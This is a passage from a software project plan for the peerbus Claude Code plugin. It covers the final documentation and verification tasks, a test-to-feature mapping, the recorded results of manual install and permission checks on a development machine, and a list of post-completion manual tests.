- [x] `CLAUDE.md`: the map (`.claude-plugin/`, `skills/`, `scripts/`, `internal/claudeplugin` and `internal/claudeplugin/gen`, `mcp.ToolNames`, `cli.Commands`, `mcp-config`, `status` mode), the import graph (`framing` ← `claudeplugin`), `make generate` under Build, `PEERBUS_PLUGIN_VERSION` (set by the launcher; read by `status` and the push decision), `PEERBUS_PLUGIN_ID` (derived and set by the launcher, step 1b of "Launcher"; read by the push decision only), `PEERBUS_BIN` and `PEERBUS_INSTALL_DIR` (launcher and installer only); invariants: one version (tag = `plugin.json` = marketplace `ref`, checked at release; dev means a note), the launcher writes nothing to stdout, the plugin never downloads (the install script is the only download the plugin offers, and it verifies `checksums.txt`), the cc push invariant names `.claude-plugin/mcp.json` too (reference, not a second rule); pitfalls: a rendered file is never edited by hand (change `framing` or the template, run `go generate ./...`), no root `.mcp.json` (why), skills run the launcher through `sh` and never a bare `peerbus`, skill frontmatter values are quoted, the skills drift check, the gitignored `bin/` as the plugin's `bin/` under `--plugin-dir`; testing: the launcher and install-script tests in the unit suite and the e2e plugin cases
- [x] `SECURITY.md`: the install script checks the binary against `checksums.txt` of the same release (integrity in transit, not a defence against a compromised release); the launcher never downloads; installs fetch the tagged tree
- [x] `CHANNELS_SCHEMA.md` sections 2 and 7 and `docs/manual-e2e-claude-channel.md`: the plugin entry form, a third-party marketplace needs the development flag, an unlisted `--channels` entry starts without registering and peerbus then drains, the `plugin:peerbus:peerbus` source
- [x] docs task: run `make deploy-validate` and `go test -race -count=1 ./cmd/peerbus/...` (the drift check reads the skills, not the docs, but nothing may break)

### Task 14: Verify acceptance criteria (chunk C gate)

Commit: `docs(plans): complete the plugin and skills plan`

**Files:**
- Modify: `docs/plans/20261202-peerbus-v2-plugin.md` (results of the checks), and whatever a check shows to be wrong

- [x] every Overview item and Technical Details table has code and a test that fails when it breaks (each task broke its own behaviour once when it added the test). Mapping: marketplace and one version (`TestManifestsAgree`, `TestCheckTag`, `TestRunCheckTag*`, the `-check-tag` step in `release.yml` and `docker.yml`); push rule table (`internal/adapter/push_test.go`, `TestPluginIDFromTheLauncher`); launcher table and step 1b (`TestLauncher*`); install script (`TestInstall*`); status versions, mode, pins and the `--json` contract (`TestModeOf*`, `TestStatusJSONContract`, `TestStatusModeAgainstABroker`, `TestStatusPins`, `TestWebhookHealthLine`); `mcp-config` (`TestMCPConfig*`); one rules source (`TestRenderedFilesAreCurrent`, `TestRenderedSkillHoldsEveryRuleInOrder`, `TestSnippetHoldsPreambleAndEveryRule`); skills name only what exists (`TestSkillsNameOnlyWhatExists`, `TestInvocation*`, `TestFrontmatterChecks`); the real binary behind the launcher (`TestPluginRealBinaryBehindTheLauncher`)
- [x] `claude plugin validate .` (the marketplace) and `claude plugin validate .claude-plugin/plugin.json` (the manifest) pass; record each warning and fix it or say why it stays (`CLAUDE.md at the plugin root` is expected). If `claude` were missing, run the `plugin-dev:plugin-validator` agent instead. Result (Claude Code 2.1.333): both "Validation passed with warnings", exit 0. Warnings, all kept: `root: CLAUDE.md at the plugin root is not loaded as project context` (expected: it is the contributors' file); the plugin directory check `ICON_MISSING` (it does not change the result; the plugin is not submitted to the plugin directory, an icon can come with a submission); the note `Hosts not declared: list what these parts reach under "network.hosts" in plugin.json` (no `network` key on purpose, see "Manifests": older Claude Code versions reject or strip unknown keys). The validator also lists `bin: peerbus`, because a local `make build` leaves `bin/peerbus` in the checkout; an install from GitHub has no `bin/`
- [x] hand checks on the development machine, everything started stopped and removed afterwards; record each result here without home paths. Run on 2026-12-02 with Claude Code 2.1.333; every model call was `timeout 180 claude -p --model claude-haiku-5-5 … < /dev/null`. Deviation from the steps below: no 15-minute waits. Each scenario got its own scratch marketplace (`pbhc-nologin`, `pbhc-ok`, `pbhc-nobin`, each added with `claude plugin marketplace add <dir> --scope local` in the project directory, so no user setting changed), so each install has its own path and none inherits another's cached failure:
  - setup: `make build`; `export PEERBUS_CONFIG_DIR=$(mktemp -d)`; a broker on `127.0.0.1:47990` with `PEERBUS_STATIC_TOKENS=alice:…,bob:…` (tokens built, not written) and `PEERBUS_DB` in a temp dir, started in the background; a temp project directory; `PEERBUS_BIN=<checkout>/bin/peerbus` exported. Result: done as written (tokens from `/dev/urandom`)
  - not logged in (run first): a scratch marketplace in a temp dir whose entry is `{"source": "url", "url": "file://<checkout>", "ref": "peerbus-v2-plugin"}`; `claude plugin marketplace add <scratch>`, `claude plugin install peerbus@<scratch name> --scope local` in the project directory; `claude mcp list` shows `plugin:peerbus:peerbus` failed, and `claude -p --debug-file <file> "…"` runs without the tools and the file holds the adapter's `peerbus: adapter: no broker address` line; a second run shows the `recent failure cached` skip; record the exact texts and correct "What happens when the server cannot start" if they differ. Result: passed, texts differ in detail and the section is corrected. The install landed at `<config dir>/plugins/cache/pbhc-nologin/peerbus/0.4.0`. The first `-p` run had no peerbus tools, and Claude said the server "failed to connect at session start (CONNECTION_CLOSED)". The debug file: `MCP server "plugin:peerbus:peerbus": version negotiation probe closed the stdio server (rmcp-class pre-init hard close); respawning pinned legacy`, then `[ERROR] "MCP server \"plugin:peerbus:peerbus\" Server stderr: peerbus plugin: note: <checkout>/bin/peerbus is a development build (0.0.0-dev); the plugin is 0.4.0\npeerbus: adapter: no broker address: run `peerbus login --url URL` or set PEERBUS_URL"`, then `[ERROR] MCP server "plugin:peerbus:peerbus" Connection failed (CONNECTION_CLOSED): Connection closed`. `claude mcp list`: `plugin:peerbus:peerbus: sh <config dir>/plugins/cache/pbhc-nologin/peerbus/0.4.0/scripts/peerbus adapter --adapter=cc - ✘ Failed to connect — CONNECTION_CLOSED: Connection closed`. The second `-p` run was skipped: no process started and no line about the server in the debug file (no `Skipping connection` or `recent failure cached` text with `-p`); Claude still said the server failed. The skip lives in `<config dir>/mcp-needs-auth-cache.json`, key `plugin:peerbus:peerbus`, value `{timestamp, id}`
  - after the 15-minute skip: `bin/peerbus login --url http://127.0.0.1:47990 --token-stdin` as alice; `bin/peerbus session use hc --dir <project>`; `claude mcp list` shows the server connected; `claude -p --model claude-haiku-5-5 "Call the peerbus bus_peers tool and report self and the peers. Then say which skill, if any, you loaded and what peerbus status reported as mode."` returns `self` `alice/hc` and mode `cc-drain` (`-p` keeps push off); the status call ran with no `--allowedTools` and no permission rule of the user's settings covering it (the skill's `allowed-tools` approved it), or record that it was refused and switch the guide to a permission rule. Result (marketplace `pbhc-ok`, no wait): passed with one finding. `claude mcp list` showed `… - ✔ Connected`. Run with `--permission-mode default` (the machine's settings default to another mode, which would decide on its own) and no rules, Claude Code refused both the `mcp__plugin_peerbus_peerbus__bus_peers` call and the `Skill(peerbus:peerbus)` invocation. Run again with `--allowedTools "mcp__plugin_peerbus_peerbus__bus_peers" "Skill(peerbus:peerbus)"` and no Bash rule: Claude loaded `peerbus:peerbus`, `bus_peers` returned `{"peers":[],"self":"alice/hc"}`, and the skill's `PEERBUS_SESSION=hc sh "<config dir>/plugins/cache/pbhc-ok/peerbus/0.4.0/scripts/peerbus" status --json` ran with no permission denial and reported `"mode":"cc-drain"`, `versions.plugin` `0.4.0`/`dev`. So `allowed-tools` approves the Bash call with the `PEERBUS_SESSION=` prefix; the skill invocation and the `bus_*` tools follow the permission mode, which the guide now says
  - the plugin id: the debug file of the installed run holds the adapter's push line with `plugin_id=peerbus@<scratch name>` (the cache path layout held); record the line without home paths, and if it says `PEERBUS_PLUGIN_ID is unset`, record the `CLAUDE_PLUGIN_ROOT` layout Claude Code used and correct step 1b of "Launcher". Result: passed, the layout held (`<config dir>/plugins/cache/<marketplace>/<plugin>/<version>`, the version being the `plugin.json` version for a `url` source): `level=INFO msg="push is off for this session" because="Claude Code on pid N is a non-interactive run (-p/--print)" plugin_version=0.4.0 plugin_id=peerbus@pbhc-ok`
  - local development: `claude --plugin-dir <checkout> -p "…bus_peers…"` in the project directory returns `self` `alice/hc`, and its debug file's push line carries `plugin_id=peerbus@inline`. Result (after `pbhc-ok` was uninstalled, so only one copy was loaded): passed, `{"peers":[],"self":"alice/hc"}` and `… because="Claude Code on pid N is a non-interactive run (-p/--print)" plugin_version=0.4.0 plugin_id=peerbus@inline`
  - no binary: with `PEERBUS_BIN=/nonexistent` and a 15-minute gap after the last failure, the debug file holds the launcher's `peerbus plugin:` line. Result (marketplace `pbhc-nobin`, no gap needed): passed, `Server stderr: peerbus plugin: PEERBUS_BIN=/nonexistent is not an executable file: fix it or unset it, or run /peerbus:peerbus-setup`, no tools, and a second run was skipped. With `PEERBUS_BIN` unset (no `peerbus` in `~/.local/bin` or on `PATH`), a `--plugin-dir` run in another directory logged `peerbus plugin: the peerbus binary is not installed (looked in ~/.local/bin and PATH): run /peerbus:peerbus-setup to install 0.4.0`. What the skip is keyed on: the cache entry's key is the server name alone, but it applies only while its `id` matches the server's current config. The `pbhc-nobin` failure (one `id`) did not stop the `--plugin-dir` run (another command path, another `id`), which replaced the entry; a second `--plugin-dir` run from a third directory was skipped, so the skip is machine-wide, not per project. `claude mcp list` ignores the skip, and its successful start cleared the `pbhc-nologin` entry
  - install script against GitHub: no release with `checksums.txt` exists for the plugin version (`v0.4.0` is not tagged; `v0.3.0` predates the current goreleaser config), so the positive run is a Post-Completion item; run `sh scripts/install.sh --version 0.3.0 --dir $(mktemp -d)` and confirm it refuses with "release v0.3.0 has no checksums.txt" and installs nothing. Result: passed, exit 1, stderr `curl: (22) The requested URL returned error: 404` then `peerbus install: release v0.3.0 has no checksums.txt (not published yet?)`, the directory left empty
  - cleanup: `claude plugin uninstall peerbus@<scratch name>`, `claude plugin marketplace remove <scratch name>`, stop the broker, remove the temp directories. Result: done for all three; `claude plugin uninstall` left `<config dir>/plugins/cache/<marketplace>/` behind, removed by hand together with the session transcripts of the temp projects, the `plugins/data/peerbus-inline` directory and the `plugin:peerbus:peerbus` entry of `mcp-needs-auth-cache.json`; afterwards `claude plugin list` and `claude plugin marketplace list` show no `pbhc-*` entry and nothing listens on 47990
- [x] **chunk C gate**: `gofumpt -l .`, `go vet -tags e2e ./...`, `GOTOOLCHAIN=go1.26.0 golangci-lint run ./...`, `go test -race -count=1 ./...`, `make e2e`, `make cross`; coverage at or above the CI floor of 85% (record the total). Result: all passed (gofumpt clean, golangci-lint 0 issues); coverage total 94.0% (`go test ./... -race -timeout 300s -coverprofile`, as CI runs it)
- [x] tick the box for moving this plan to `docs/plans/completed/` without moving it

### Task 15: [Final] Update documentation

Commit: `docs: final pass for the plugin and skills`

**Files:**
- Modify: `README.md`, `CLAUDE.md`, `CONTRIBUTING.md`, `docs/integrations/*.md`, `skills/*/SKILL.md` where they drifted

- [x] re-read README, CLAUDE.md, CONTRIBUTING.md, the guides and both skills against the final code (commands, flags, env vars, file paths, the mode vocabulary, the `--json` contract, the launcher and adapter lines, the push rule); fix drift from review rounds; `go generate ./...` changes no rendered file
- [x] run `go generate ./... && go test -race -count=1 ./cmd/peerbus/... ./internal/claudeplugin/...` (`TestRenderedFilesAreCurrent` is the drift check)
- [x] move this plan to `docs/plans/completed/` (tick only; the harness moves it)

## Post-Completion

- **Interactive channel push through the plugin** (manual; `-p` ignores the development flag): with the broker, login and binding of Task 14 and the plugin installed, run `claude --dangerously-load-development-channels plugin:peerbus@<marketplace>` in the project directory; accept the development-channels dialog; confirm the startup notice names the entry; in `/mcp` the server is connected; from another terminal, as bob (`PEERBUS_CONFIG_DIR` of bob), `peerbus session use desk` and `peerbus send --to alice/hc "hello from bob"`; the message appears in the session as a channel event (`<channel source="plugin:peerbus:peerbus" …>` with the `[peerbus]` header and `| ` body); ask Claude to load the `peerbus` skill: it reports mode `cc-push`; `peerbus status --session hc` in a terminal shows a stream attached; quit and confirm the session is no longer attached.
- **The safe forms drain**: `claude --channels plugin:peerbus@<marketplace>`: the startup notice says the channel does not register, the adapter's log says push is off (`--channels` reason), and a message sent meanwhile waits for `bus_drain`, nothing lost. `claude --dangerously-load-development-channels server:peerbus` with only the plugin installed: nothing registers and the plugin's adapter drains. Choosing "Exit" in the development-channels dialog quits Claude Code.
- **`--plugin-dir` entry**: confirm that `--dangerously-load-development-channels plugin:peerbus@inline` registers a plugin loaded with `--plugin-dir` (the launcher derives `peerbus@inline` for it), and correct the guide and step 1b of "Launcher" if the name differs.
- **Install script against the first release** made with this configuration: `sh scripts/install.sh` from a clean `HOME`, then the launcher finds the binary and `claude mcp list` shows the server connected.
- **GitHub-sourced install**: after the first release, `claude plugin marketplace add nnemirovsky/peerbus` and `claude plugin install peerbus@peerbus` fetch the tagged tree (its `plugin.json` version equals the tag), with the default branch ahead of it.
- **Plugin update path**: after the second release, `claude plugin update peerbus@peerbus` with the old binary installed: the server fails with the launcher's line, `/peerbus:peerbus-setup` installs the new binary, `/mcp` Reconnect brings the tools back.
- **Windows**: the plugin's `sh` launcher under Claude Code on windows, and the documented manual install steps.
- **Codex**: a Codex session with the `mcp-config codex` output, the login in a non-default `PEERBUS_CONFIG_DIR`, reaches the broker through `env_vars`.
- Optional: run `claude plugin validate` in CI once a pinned Claude Code CLI can run there without credentials.
